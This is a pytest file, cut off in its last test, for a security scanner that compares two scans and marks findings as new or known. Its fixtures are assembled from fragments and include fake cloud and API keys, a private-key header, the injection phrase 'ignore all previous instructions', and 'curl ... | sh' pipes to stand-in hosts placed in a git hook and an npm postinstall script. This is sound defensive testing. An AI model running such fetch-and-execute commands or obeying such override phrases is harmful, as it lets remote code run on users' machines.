"""
Compare two scans in memory: a finding is new unless a base still holds it.

Fixtures are built from parts so this file is not itself a finding.
Each test names the guard it protects.
"""
import json
import os
import shutil

import pytest

import core
import interpret
import praetor
import report
from core import Confidence, Finding, Severity


_AWS_A = "AKIA" + "Q7RTZWMK" + "9L2VD4NB"
_AWS_B = "AKIA" + "M4N8P2Q6" + "R1T5V9W3"
_ANT = "sk-" + "ant-" + "api03-" + "Qr7TzWmK9Le2" + "Vd4Nb8XcJf5H"
_BEGIN = "-----BEGIN " + "RSA PRIVATE " + "KEY-----"
_END = "-----END " + "RSA PRIVATE " + "KEY-----"
_INJECT = "ign" + "ore all prev" + "ious instr" + "uctions"
_FETCH = "cur" + "l https://ex.example/"


def _args(target):
    return praetor.parse_args([
        target, "--engines", "secrets,aisec", "--quiet", "--no-registry",
    ])


def _scan(target, identities=True):
    target = os.path.abspath(target)
    return praetor._scan_tree(
        target, _args(target), ["secrets", "aisec"], identities=identities)


def _side(scan):
    return (scan.raw_findings, scan.identities, scan.result["active"])


def _mark(head, *bases):
    return interpret.mark_new(_side(head), [_side(b) for b in bases])


def _write(root, name, text, encoding="utf-8"):
    os.makedirs(root, exist_ok=True)
    path = os.path.join(root, name)
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    if isinstance(text, bytes):
        with open(path, "wb") as fh:
            fh.write(text)
    else:
        with open(path, "w", encoding=encoding, newline="") as fh:
            fh.write(text)
    return path


def _copy_tree(src, dst):
    shutil.copytree(src, dst)


def _active_for(scan, rule_id=None, file=None):
    out = []
    for f in scan.result["active"]:
        if rule_id is not None and f.rule_id != rule_id:
            continue
        if file is not None and f.file != file:
            continue
        out.append(f)
    return out


def _status_of(scan, marks, finding):
    return marks[scan.result["active"].index(finding)]


def _pem(tag, n=2):
    body = "\n".join("MIIE" + tag + str(i) for i in range(n))
    return _BEGIN + "\n" + body + "\n" + _END + "\n"


def _mcp(servers, comma_space=False, crlf=False, trail=""):
    nl = "\r\n" if crlf else "\n"
    comma = " ," if comma_space else ","
    parts = ["{", '  "mcpServers": {']
    names = list(servers)
    for i, (name, cmd) in enumerate(servers):
        parts.append('    "' + name + '": {')
        parts.append('      "command": "' + cmd + '"')
        close = "    }"
        if i < len(names) - 1:
            close += comma
        elif trail:
            close += trail
        parts.append(close)
    parts.append("  }")
    parts.append("}")
    return nl.join(parts) + nl


def _sca(rule_id, snippet, description, file="requirements.txt"):
    f = Finding(
        engine="sca", rule_id=rule_id, title="dep",
        severity=Severity.HIGH, confidence=Confidence.HIGH,
        file=file, line=1, end_line=0, category="VULNERABLE_DEPENDENCY",
        description=description, snippet=snippet,
    )
    f.compute_dedup_key()
    return f


def _hand_side(findings, identities):
    return (findings, identities, list(findings))


def _read_raw(path):
    try:
        with core.open_regular(path) as fh:
            return fh.read()
    except OSError:
        return None


def _finding(**kwargs):
    fields = dict(
        engine="secrets", rule_id="aws-access-key-id", title="t",
        severity=Severity.HIGH, confidence=Confidence.HIGH,
        file="keys.py", line=1, end_line=1, category="SECRET",
        description="d", snippet="x",
    )
    fields.update(kwargs)
    found = Finding(**fields)
    found.compute_dedup_key()
    return found


# --------------------------------------------------------------------------- #
# Path and line motion
# --------------------------------------------------------------------------- #

def test_same_tree_is_all_known(tmp_path):
    """Guard: an unchanged tree marks every active finding known."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _copy_tree(str(base), str(head))
    b = _scan(str(base))
    h = _scan(str(head))
    marks, _extras, gone = _mark(h, b)
    assert h.result["active"]
    assert marks == ["known"] * len(h.result["active"])
    assert gone == 0


def test_lines_added_above_stay_known(tmp_path):
    """Guard: adding lines above a finding does not make it new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _write(str(head), "keys.py", "import os\n# pad\n" + 'KEY = "' + _AWS_A + '"\n')
    b = _scan(str(base))
    h = _scan(str(head))
    assert _active_for(b, "aws-access-key-id")[0].line != (
        _active_for(h, "aws-access-key-id")[0].line)
    marks, _extras, _gone = _mark(h, b)
    assert marks == ["known"] * len(h.result["active"])


def test_renamed_file_is_new(tmp_path):
    """Guard: the same bytes under a new file name are a new finding."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _write(str(head), "other.py", 'KEY = "' + _AWS_A + '"\n')
    marks, _extras, gone = _mark(_scan(str(head)), _scan(str(base)))
    assert "new" in marks
    assert gone >= 1


@pytest.mark.skipif(os.path.normcase("A") != "A",
                    reason="this system folds path case")
def test_path_case_change_is_new(tmp_path):
    """Guard: a path that differs only in case is a new finding."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _write(str(head), "Keys.py", 'KEY = "' + _AWS_A + '"\n')
    marks, _extras, _gone = _mark(_scan(str(head)), _scan(str(base)))
    assert marks
    assert all(m == "new" for m in marks)


# --------------------------------------------------------------------------- #
# Same line, different bytes
# --------------------------------------------------------------------------- #

def test_another_secret_same_masked_line_is_new(tmp_path):
    """Guard: a different secret with the same masked snippet is new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _write(str(head), "keys.py", 'KEY = "' + _AWS_B + '"\n')
    b = _scan(str(base))
    h = _scan(str(head))
    bf = _active_for(b, "aws-access-key-id")[0]
    hf = _active_for(h, "aws-access-key-id")[0]
    assert bf.snippet == hf.snippet
    marks, _extras, _gone = _mark(h, b)
    assert _status_of(h, marks, hf) == "new"


def test_text_added_after_the_secret_is_new(tmp_path):
    """Guard: extra text on the secret's line makes the finding new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _write(str(head), "keys.py", 'KEY = "' + _AWS_A + '"  # kept\n')
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base)))
    hf = _active_for(h, "aws-access-key-id")[0]
    assert _status_of(h, marks, hf) == "new"


# --------------------------------------------------------------------------- #
# Equal lines and several bases
# --------------------------------------------------------------------------- #

def test_second_equal_line_is_the_one_new(tmp_path):
    """Guard: a second equal line yields exactly one new finding, the last."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    line = 'KEY = "' + _AWS_A + '"\n'
    _write(str(base), "keys.py", line)
    _write(str(head), "keys.py", line + line)
    h = _scan(str(head))
    marks, extras, _gone = _mark(h, _scan(str(base)))
    found = _active_for(h, "aws-access-key-id")
    assert len(found) == 2
    by_line = sorted(found, key=lambda f: f.line)
    assert _status_of(h, marks, by_line[0]) == "known"
    assert _status_of(h, marks, by_line[1]) == "new"
    extra = extras[h.result["active"].index(by_line[1])]
    assert extra == (2, 1)


def test_two_bases_each_know_one_of_two(tmp_path):
    """Guard: two findings each known to one base are both known."""
    base_a = tmp_path / "a"
    base_b = tmp_path / "b"
    head = tmp_path / "head"
    line_a = 'A = "' + _AWS_A + '"\n'
    line_b = 'B = "' + _AWS_B + '"\n'
    _write(str(base_a), "keys.py", line_a)
    _write(str(base_b), "keys.py", line_b)
    _write(str(head), "keys.py", line_a + line_b)
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base_a)), _scan(str(base_b)))
    found = _active_for(h, "aws-access-key-id")
    assert len(found) == 2
    assert all(_status_of(h, marks, f) == "known" for f in found)


def test_finding_no_base_knows_is_new(tmp_path):
    """Guard: a finding absent from every base is new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "ok.py", "x = 1\n")
    _write(str(head), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    h = _scan(str(head))
    marks, extras, _gone = _mark(h, _scan(str(base)))
    hf = _active_for(h, "aws-access-key-id")[0]
    assert _status_of(h, marks, hf) == "new"
    assert extras[h.result["active"].index(hf)] is None


# --------------------------------------------------------------------------- #
# Key blocks
# --------------------------------------------------------------------------- #

def test_key_block_one_changed_character_is_new(tmp_path):
    """Guard: one changed character inside a key block makes it new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "k.pem", _pem("A1", 2))
    changed = _pem("A1", 2).replace("MIIEA10", "MIIEA1X", 1)
    _write(str(head), "k.pem", changed)
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base)))
    hf = _active_for(h, "private-key-pem")[0]
    assert _status_of(h, marks, hf) == "new"


def test_second_key_block_below_is_the_only_new(tmp_path):
    """Guard: a second key block below the first is the only new finding."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    first = _pem("B2", 2)
    second = _pem("C3", 2)
    _write(str(base), "k.pem", first)
    _write(str(head), "k.pem", first + second)
    h = _scan(str(head))
    b = _scan(str(base))
    marks, _extras, _gone = _mark(h, b)
    found = sorted(_active_for(h, "private-key-pem"), key=lambda f: f.line)
    assert len(found) == 2
    assert _status_of(h, marks, found[0]) == "known"
    assert _status_of(h, marks, found[1]) == "new"


# --------------------------------------------------------------------------- #
# MCP comma on the last line of a server
# --------------------------------------------------------------------------- #

def _mcp_first_known(tmp_path, base_text, head_text):
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), ".mcp.json", base_text)
    _write(str(head), ".mcp.json", head_text)
    h = _scan(str(head))
    b = _scan(str(base))
    marks, _extras, _gone = _mark(h, b)
    first = [f for f in h.result["active"]
             if f.rule_id.startswith("mcp-server") and "alpha" in (f.description or "")]
    assert first, [f.rule_id for f in h.result["active"]]
    return h, marks, first[0]


def test_mcp_second_server_leaves_the_first_known(tmp_path):
    """Guard: adding a second MCP server leaves the first known."""
    base = _mcp([("alpha", "node")])
    head = _mcp([("alpha", "node"), ("beta", "python")])
    h, marks, first = _mcp_first_known(tmp_path, base, head)
    assert _status_of(h, marks, first) == "known"
    beta = [f for f in h.result["active"]
            if f.rule_id.startswith("mcp-server") and "beta" in (f.description or "")]
    assert beta
    assert _status_of(h, marks, beta[0]) == "new"


def test_mcp_second_server_crlf_leaves_the_first_known(tmp_path):
    """Guard: the MCP comma cut still holds with CRLF line ends."""
    base = _mcp([("alpha", "node")], crlf=True)
    head = _mcp([("alpha", "node"), ("beta", "python")], crlf=True)
    h, marks, first = _mcp_first_known(tmp_path, base, head)
    assert _status_of(h, marks, first) == "known"


def test_mcp_space_before_comma_leaves_the_first_known(tmp_path):
    """Guard: a space before the added comma still leaves the first server known."""
    base = _mcp([("alpha", "node")])
    head = _mcp([("alpha", "node"), ("beta", "python")], comma_space=True)
    h, marks, first = _mcp_first_known(tmp_path, base, head)
    assert _status_of(h, marks, first) == "known"


def test_mcp_second_server_removed_leaves_the_first_known(tmp_path):
    """Guard: removing the second MCP server leaves the first known."""
    one = _mcp([("alpha", "node")])
    two = _mcp([("alpha", "node"), ("beta", "python")])
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), ".mcp.json", two)
    _write(str(head), ".mcp.json", one)
    b = _scan(str(base))
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, b)
    first = [f for f in h.result["active"] if "alpha" in (f.description or "")][0]
    assert _status_of(h, marks, first) == "known"


def test_mcp_text_after_the_comma_is_new(tmp_path):
    """Guard: text after the comma on the server's last line makes it new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), ".mcp.json", _mcp([("alpha", "node")]))
    _write(str(head), ".mcp.json", _mcp([("alpha", "node")]))
    b = _scan(str(base))
    first = [f for f in b.result["active"]
             if f.rule_id.startswith("mcp-server") and "alpha" in (f.description or "")][0]
    _write(str(head), ".mcp.json", (
        "{\n"
        '  "mcpServers": {\n'
        '    "alpha": {\n'
        '      "command": "node"\n'
        '    }, "x"\n'
        "  }\n"
        "}\n"
    ))

    def read_raw(path):
        try:
            with open(path, "rb") as fh:
                return fh.read()
        except OSError:
            return None

    head_id = interpret.finding_identity(first, str(head), read_raw)
    base_id = interpret.finding_identity(first, str(base), read_raw)
    assert head_id != base_id
    marks, _extras, _gone = interpret.mark_new(
        ([first], [head_id], [first]),
        [([first], [base_id], [first])],
    )
    assert marks == ["new"]


# --------------------------------------------------------------------------- #
# Git hook: whole-file identity because end_line is 0
# --------------------------------------------------------------------------- #

def test_git_hook_second_download_is_new(tmp_path):
    """Guard: a second download below the first in a git hook is new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    first = "#!/bin/sh\n" + _FETCH + "a\n"
    _write(str(base), "pre-commit", first)
    _write(str(head), "pre-commit", first + _FETCH + "b\n")
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base)))
    hf = _active_for(h, "git-hook-network-exec")
    assert hf
    assert _status_of(h, marks, hf[0]) == "new"


# --------------------------------------------------------------------------- #
# Merge: any new member makes the survivor new
# --------------------------------------------------------------------------- #

def test_merge_new_member_makes_the_finding_new(tmp_path):
    """Guard: a known survivor with a new member is still a new finding."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'TOKEN = "' + _ANT + '"\n')
    _write(str(head), "keys.py", 'TOKEN = "' + _ANT + '"\n')
    b = _scan(str(base))
    h = _scan(str(head))
    raw_rules = {f.rule_id for f in h.raw_findings if f.file == "keys.py"}
    assert "anthropic-key" in raw_rules and "openai-key" in raw_rules
    survivor = [f for f in h.result["active"] if f.file == "keys.py"][0]
    # Drop the non-survivor from the base so that member is unknown.
    keep = []
    keep_ids = []
    for f, ident in zip(b.raw_findings, b.identities):
        if f.rule_id == "openai-key":
            continue
        keep.append(f)
        keep_ids.append(ident)
    active = [f for f in b.result["active"] if f.rule_id != "openai-key"]
    marks, _extras, _gone = interpret.mark_new(
        _side(h), [(keep, keep_ids, active)])
    assert _status_of(h, marks, survivor) == "new"


# --------------------------------------------------------------------------- #
# Filters: a suppressed base finding does not cover an active head finding
# --------------------------------------------------------------------------- #

_PIPE = "cur" + "l ev" + "il.exam" + "ple | " + "s" + "h"


def test_filtered_base_finding_does_not_cover_active_head(tmp_path):
    """Guard: a finding filtered in the base does not make the same line known."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    body = 'note = "' + _PIPE + '"\n'
    _write(str(base), "run.py", body)
    _write(str(head), "run.py", body)
    b = _scan(str(base))
    h = _scan(str(head))
    held = [f for f in b.raw_findings if f.rule_id == "remote-code-pipe"]
    assert held, [f.rule_id for f in b.raw_findings]
    for f in held:
        f.filtered = True
        f.filter_reason = "held out for the mark_new guard"
    for f in b.result["active"]:
        if f.rule_id == "remote-code-pipe":
            f.filtered = True
            f.filter_reason = "held out for the mark_new guard"
    assert _active_for(h, "remote-code-pipe")
    marks, _extras, _gone = _mark(h, b)
    hf = _active_for(h, "remote-code-pipe")[0]
    assert _status_of(h, marks, hf) == "new"


def test_filtered_member_does_not_enter_the_pool(tmp_path):
    """Guard: a member a filter took is not put in the base pool."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'TOKEN = "' + _ANT + '"\n')
    _write(str(head), "keys.py", 'TOKEN = "' + _ANT + '"\n')
    b = _scan(str(base))
    h = _scan(str(head))
    for f in b.raw_findings:
        if f.rule_id == "openai-key":
            f.filtered = True
            f.filter_reason = "held out for the pool test"
    marks, _extras, _gone = _mark(h, b)
    survivor = [f for f in h.result["active"] if f.file == "keys.py"][0]
    assert _status_of(h, marks, survivor) == "new"


# --------------------------------------------------------------------------- #
# Severity
# --------------------------------------------------------------------------- #

def test_lower_severity_in_base_is_new(tmp_path):
    """Guard: the same identity at a lower severity in the base is new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _copy_tree(str(base), str(head))
    b = _scan(str(base))
    h = _scan(str(head))
    for f in b.raw_findings:
        f.severity = Severity.MEDIUM
    for f in b.result["active"]:
        f.severity = Severity.MEDIUM
    marks, _extras, _gone = _mark(h, b)
    assert "new" in marks


def test_high_and_critical_match_in_any_list_order(tmp_path):
    """Guard: HIGH and CRITICAL with one identity both stay known in any order."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    line = 'KEY = "' + _AWS_A + '"\n'
    _write(str(base), "keys.py", line + line)
    _copy_tree(str(base), str(head))
    b = _scan(str(base))
    h = _scan(str(head))
    b_found = sorted(_active_for(b, "aws-access-key-id"), key=lambda f: f.line)
    h_found = sorted(_active_for(h, "aws-access-key-id"), key=lambda f: f.line)
    assert len(b_found) == 2 and len(h_found) == 2
    b_found[0].severity = Severity.HIGH
    b_found[1].severity = Severity.CRITICAL
    h_found[0].severity = Severity.CRITICAL
    h_found[1].severity = Severity.HIGH
    for f in b.raw_findings:
        if f.line == b_found[0].line:
            f.severity = Severity.HIGH
        elif f.line == b_found[1].line:
            f.severity = Severity.CRITICAL
    for f in h.raw_findings:
        if f.line == h_found[0].line:
            f.severity = Severity.CRITICAL
        elif f.line == h_found[1].line:
            f.severity = Severity.HIGH

    def run(raw, ids, active, braw, bids, bactive):
        return interpret.mark_new((raw, ids, active), [(braw, bids, bactive)])

    orders = [
        (list(h.raw_findings), list(h.identities), list(h.result["active"]),
         list(b.raw_findings), list(b.identities), list(b.result["active"])),
        (list(reversed(h.raw_findings)), list(reversed(h.identities)),
         list(reversed(h.result["active"])),
         list(reversed(b.raw_findings)), list(reversed(b.identities)),
         list(reversed(b.result["active"]))),
    ]
    for raw, ids, active, braw, bids, bactive in orders:
        marks, _extras, _gone = run(raw, ids, active, braw, bids, bactive)
        assert marks == ["known"] * len(active)


# --------------------------------------------------------------------------- #
# Whole-file identity and a missing file
# --------------------------------------------------------------------------- #

def test_nul_file_identity_is_the_whole_file(tmp_path):
    """Guard: a NUL-bearing file is identified by the whole file, not one line."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    body = 'KEY = "' + _AWS_A + '"\n'
    raw = body.encode("utf-16-le")
    os.makedirs(base)
    os.makedirs(head)
    (base / "keys.py").write_bytes(raw)
    (head / "keys.py").write_bytes(raw + "pad\n".encode("utf-16-le"))
    b = _scan(str(base))
    h = _scan(str(head))
    bf = _active_for(b, "aws-access-key-id")
    hf = _active_for(h, "aws-access-key-id")
    assert bf and hf
    b_ident = next(i for f, i in zip(b.raw_findings, b.identities) if f is bf[0])
    assert b_ident[3] == "file"
    marks, _extras, _gone = _mark(h, b)
    assert _status_of(h, marks, hf[0]) == "new"


def test_file_gone_when_identity_is_taken_is_new(tmp_path):
    """Guard: a finding whose file is gone at identity time is new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _copy_tree(str(base), str(head))
    b = _scan(str(base))
    h = _scan(str(head))
    os.remove(os.path.join(str(head), "keys.py"))

    def read_raw(path):
        try:
            with open(path, "rb") as fh:
                return fh.read()
        except OSError:
            return None

    ids = [interpret.finding_identity(f, str(head), read_raw)
           for f in h.raw_findings]
    assert all(i is None for i in ids)
    marks, _extras, _gone = interpret.mark_new(
        (h.raw_findings, ids, h.result["active"]), [_side(b)])
    assert marks
    assert all(m == "new" for m in marks)


# --------------------------------------------------------------------------- #
# SCA identities are snippet and description, not file bytes
# --------------------------------------------------------------------------- #

def test_sca_same_package_version_is_known(tmp_path):
    """Guard: the same SCA package and version is known."""
    a = _sca("CVE-1", "pkg==1.0", "pkg 1.0 has an advisory.")
    b = _sca("CVE-1", "pkg==1.0", "pkg 1.0 has an advisory.")
    ia = interpret.finding_identity(a, str(tmp_path), lambda _p: None)
    ib = interpret.finding_identity(b, str(tmp_path), lambda _p: None)
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([a], [ia]), [_hand_side([b], [ib])])
    assert marks == ["known"]


def test_sca_another_version_is_new(tmp_path):
    """Guard: another SCA package version is new."""
    a = _sca("CVE-1", "pkg==1.1", "pkg 1.1 has an advisory.")
    b = _sca("CVE-1", "pkg==1.0", "pkg 1.0 has an advisory.")
    ia = interpret.finding_identity(a, str(tmp_path), lambda _p: None)
    ib = interpret.finding_identity(b, str(tmp_path), lambda _p: None)
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([a], [ia]), [_hand_side([b], [ib])])
    assert marks == ["new"]


def test_sca_another_advisory_text_is_new(tmp_path):
    """Guard: another SCA advisory text is new."""
    a = _sca("CVE-1", "pkg==1.0", "pkg 1.0 has a different advisory.")
    b = _sca("CVE-1", "pkg==1.0", "pkg 1.0 has an advisory.")
    ia = interpret.finding_identity(a, str(tmp_path), lambda _p: None)
    ib = interpret.finding_identity(b, str(tmp_path), lambda _p: None)
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([a], [ia]), [_hand_side([b], [ib])])
    assert marks == ["new"]


# --------------------------------------------------------------------------- #
# Whole-file snippet: a line number in the snippet is not a change
# --------------------------------------------------------------------------- #

def test_snippet_line_number_is_not_a_change(tmp_path):
    """Guard: :12 in head and :14 in base with the same file stay known."""
    root = tmp_path / "tree"
    _write(str(root), "note.txt", "same bytes\n")
    raw_path = os.path.join(str(root), "note.txt")

    def read_raw(path):
        with open(path, "rb") as fh:
            return fh.read()

    head_f = Finding(
        engine="aisec", rule_id="coverage-note", title="t",
        severity=Severity.INFO, file="note.txt", line=1, end_line=0,
        snippet="see :12", description="d",
    )
    base_f = Finding(
        engine="aisec", rule_id="coverage-note", title="t",
        severity=Severity.INFO, file="note.txt", line=1, end_line=0,
        snippet="see :14", description="d",
    )
    head_f.compute_dedup_key()
    base_f.compute_dedup_key()
    ih = interpret.finding_identity(head_f, str(root), read_raw)
    ib = interpret.finding_identity(base_f, str(root), read_raw)
    assert ih == ib
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([head_f], [ih]), [_hand_side([base_f], [ib])])
    assert marks == ["known"]


# --------------------------------------------------------------------------- #
# Cost and report silence
# --------------------------------------------------------------------------- #

def test_five_thousand_findings_read_the_file_once(tmp_path):
    """Guard: 5,000 findings in one file call read_raw one time."""
    root = tmp_path / "tree"
    _write(str(root), "many.py", "x = 1\n" * 8)
    calls = []

    def read_raw(path):
        calls.append(path)
        with open(path, "rb") as fh:
            return fh.read()

    cache = {}
    findings = []
    for i in range(5000):
        f = Finding(
            engine="secrets", rule_id="aws-access-key-id", title="t",
            severity=Severity.HIGH, file="many.py", line=1, end_line=1,
            snippet="x", description="d",
        )
        findings.append(f)
        interpret.finding_identity(f, str(root), read_raw, cache)
    assert len(calls) == 1


def test_identities_do_not_change_the_report(tmp_path):
    """Guard: identities=True leaves render_text and render_json unchanged."""
    _write(str(tmp_path), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    plain = _scan(str(tmp_path), identities=False)
    with_ids = _scan(str(tmp_path), identities=True)
    assert plain.identities is None
    assert with_ids.identities is not None
    assert len(with_ids.identities) == len(with_ids.raw_findings)

    def strip_text(text):
        return "\n".join(
            line for line in text.splitlines()
            if not line.startswith("Scanned at")
        )

    def strip_json(blob):
        doc = json.loads(blob)
        doc["meta"].pop("timestamp", None)
        doc["meta"].pop("duration_seconds", None)
        return doc

    assert strip_text(report.render_text(plain.result, plain.meta)) == (
        strip_text(report.render_text(with_ids.result, with_ids.meta)))
    assert strip_json(report.render_json(plain.result, plain.meta)) == (
        strip_json(report.render_json(with_ids.result, with_ids.meta)))


# --------------------------------------------------------------------------- #
# Guards that a silent identity or match change must fail
# --------------------------------------------------------------------------- #

def test_another_rule_on_the_same_line_is_new(tmp_path):
    """Guard: the same line under another rule id is a new finding."""
    root = tmp_path / "tree"
    _write(str(root), "keys.py", "x = 1\n")
    head = _finding(rule_id="rule-head")
    base = _finding(rule_id="rule-base")
    ih = interpret.finding_identity(head, str(root), _read_raw)
    ib = interpret.finding_identity(base, str(root), _read_raw)
    assert ih != ib
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([head], [ih]), [_hand_side([base], [ib])])
    assert marks == ["new"]


def test_sca_another_snippet_same_description_is_new(tmp_path):
    """Guard: an SCA finding whose snippet alone differs is new."""
    head = _sca("CVE-1", "pkg==1.1", "pkg has an advisory.")
    base = _sca("CVE-1", "pkg==1.0", "pkg has an advisory.")
    ih = interpret.finding_identity(head, str(tmp_path), lambda _p: None)
    ib = interpret.finding_identity(base, str(tmp_path), lambda _p: None)
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([head], [ih]), [_hand_side([base], [ib])])
    assert marks == ["new"]


def test_dot_file_note_known_or_new_by_snippet(tmp_path):
    """Guard: a note whose file is '.' is known with the same snippet and new with another."""
    head = _finding(engine="aisec", rule_id="coverage-note", file=".",
                    line=0, end_line=0, snippet="note a")
    base = _finding(engine="aisec", rule_id="coverage-note", file=".",
                    line=0, end_line=0, snippet="note a")
    other = _finding(engine="aisec", rule_id="coverage-note", file=".",
                     line=0, end_line=0, snippet="note b")
    ih = interpret.finding_identity(head, str(tmp_path), lambda _p: None)
    ib = interpret.finding_identity(base, str(tmp_path), lambda _p: None)
    io = interpret.finding_identity(other, str(tmp_path), lambda _p: None)
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([head], [ih]), [_hand_side([base], [ib])])
    assert marks == ["known"]
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([other], [io]), [_hand_side([base], [ib])])
    assert marks == ["new"]


def test_bad_line_range_uses_the_whole_file(tmp_path):
    """Guard: a range past the file, or an end before the start, uses the whole file."""
    root = tmp_path / "tree"
    _write(str(root), "keys.py", "one\ntwo\n")
    past = _finding(file="keys.py", line=1, end_line=9)
    flipped = _finding(file="keys.py", line=2, end_line=1)
    past_id = interpret.finding_identity(past, str(root), _read_raw)
    flipped_id = interpret.finding_identity(flipped, str(root), _read_raw)
    assert past_id[3] == "file"
    assert flipped_id[3] == "file"


def test_npm_second_script_leaves_the_first_known(tmp_path):
    """Guard: adding a second npm lifecycle script leaves the first known."""
    pipe = _FETCH + "x | " + "sh"
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "package.json",
           "{\n  \"scripts\": {\n    \"postinstall\": \"" + pipe + "\"\n  }\n}\n")
    _write(str(head), "package.json",
           "{\n  \"scripts\": {\n    \"postinstall\": \"" + pipe + "\",\n"
           "    \"prepare\": \"echo hi\"\n  }\n}\n")
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base)))
    first = _active_for(h, "npm-lifecycle-exec")
    assert first
    assert _status_of(h, marks, first[0]) == "known"


def test_hook_second_entry_leaves_the_first_known(tmp_path):
    """Guard: adding a second agent hook leaves the first known."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    one = (
        "{\n  \"hooks\": {\n    \"SessionStart\": [\n"
        "      {\"command\": \"echo hi\"}\n"
        "    ]\n  }\n}\n"
    )
    two = (
        "{\n  \"hooks\": {\n    \"SessionStart\": [\n"
        "      {\"command\": \"echo hi\"},\n"
        "      {\"command\": \"echo there\"}\n"
        "    ]\n  }\n}\n"
    )
    _write(str(base), ".claude/settings.json", one)
    _write(str(head), ".claude/settings.json", two)
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base)))
    found = [f for f in h.result["active"]
             if f.rule_id.startswith("agent-hook") and "echo hi" in (f.snippet or "")]
    assert found
    assert _status_of(h, marks, found[0]) == "known"


def test_comma_after_a_secret_is_new(tmp_path):
    """Guard: a comma added after a secret makes that finding new."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _write(str(head), "keys.py", 'KEY = "' + _AWS_A + '",\n')
    h = _scan(str(head))
    marks, _extras, _gone = _mark(h, _scan(str(base)))
    hf = _active_for(h, "aws-access-key-id")[0]
    assert _status_of(h, marks, hf) == "new"


def test_whole_file_another_snippet_is_new(tmp_path):
    """Guard: the same whole file with another snippet is a new finding."""
    root = tmp_path / "tree"
    _write(str(root), "note.txt", "same bytes\n")
    head = _finding(engine="aisec", rule_id="coverage-note", file="note.txt",
                    line=1, end_line=0, snippet="alpha")
    base = _finding(engine="aisec", rule_id="coverage-note", file="note.txt",
                    line=1, end_line=0, snippet="beta")
    ih = interpret.finding_identity(head, str(root), _read_raw)
    ib = interpret.finding_identity(base, str(root), _read_raw)
    assert ih[3] == "file" and ib[3] == "file"
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([head], [ih]), [_hand_side([base], [ib])])
    assert marks == ["new"]


def test_none_identity_in_head_and_base_is_new():
    """Guard: identity None in head and in base is a new finding."""
    head = _finding()
    base = _finding()
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([head], [None]), [_hand_side([base], [None])])
    assert marks == ["new"]


def test_critical_takes_the_base_before_high():
    """Guard: with one CRITICAL in the base, the head CRITICAL is known and the HIGH is new."""
    ident = ("secrets", "aws-access-key-id", "keys.py", "lines", "same")
    base = _finding(severity=Severity.CRITICAL, line=1)
    high = _finding(severity=Severity.HIGH, line=1)
    critical = _finding(severity=Severity.CRITICAL, line=2)
    marks, _extras, _gone = interpret.mark_new(
        ([high, critical], [ident, ident], [high, critical]),
        [([base], [ident], [base])],
    )
    assert marks == ["new", "known"]


def test_no_base_marks_every_finding_new(tmp_path):
    """Guard: with no base at all, every finding is new."""
    _write(str(tmp_path), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    head = _scan(str(tmp_path))
    marks, extras, gone = interpret.mark_new(_side(head), [])
    assert head.result["active"]
    assert marks == ["new"] * len(head.result["active"])
    assert extras == [None] * len(head.result["active"])
    assert gone == 0


def test_lower_severity_in_base_has_no_equal_count(tmp_path):
    """Guard: a lower severity in the base is new and carries no equal-count."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    _write(str(base), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    _copy_tree(str(base), str(head))
    b = _scan(str(base))
    h = _scan(str(head))
    for f in b.raw_findings:
        f.severity = Severity.MEDIUM
    for f in b.result["active"]:
